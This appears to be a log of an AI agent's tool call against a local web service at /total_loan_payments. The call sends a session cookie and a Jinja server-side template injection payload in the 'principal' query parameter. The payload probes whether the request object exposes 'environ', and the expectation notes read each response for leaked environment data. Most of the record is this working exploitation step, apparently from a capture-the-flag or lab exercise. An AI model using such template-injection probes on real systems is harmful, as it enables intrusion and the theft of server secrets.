# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; if 400 forbidden chars then environ key not in str(request); if 400 not-a-number then request stringifies to non-number, may contain environ info; if 200 with number then parsed as number, less informative","directly_call_identifier":"probe_environ_in_request_str","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%if 'environ' in (request ~ '')%}{%print(1)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

